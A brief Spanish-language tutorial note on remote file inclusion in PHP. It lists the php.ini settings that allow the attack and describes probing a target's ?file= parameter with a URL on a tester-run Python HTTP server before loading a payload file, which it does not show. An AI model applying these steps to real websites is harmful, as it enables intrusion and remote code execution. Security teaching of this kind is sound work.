Remote file inclusion en php

Este ataque es posible si en el archivo de configuracion "" tiene los siguientes parametros on o enabled.

allow_url_fopen on on

allow_url_include

esta configuraciópn la podemos ver atraves de la función php.info.

Manualmente podemos comprobar que se puede comprometer de la siguientes comprobaciones:

Lo primero que en la url despues del .php podemos añadir ?file=dmsfj y ver si carga una pagina en blanco.

1- creando con python un server http " python -m http.server 8080 y cargar un archivo con un texto. añadir nuestra url despues del .php?file=192.0.1.19:8080/prueba.txt.

también simplemente viendo si esta haciendo peticiones a nuestro server creado en pyton.

Una vez realizado esto creamos un archivo con el payload que queramos.


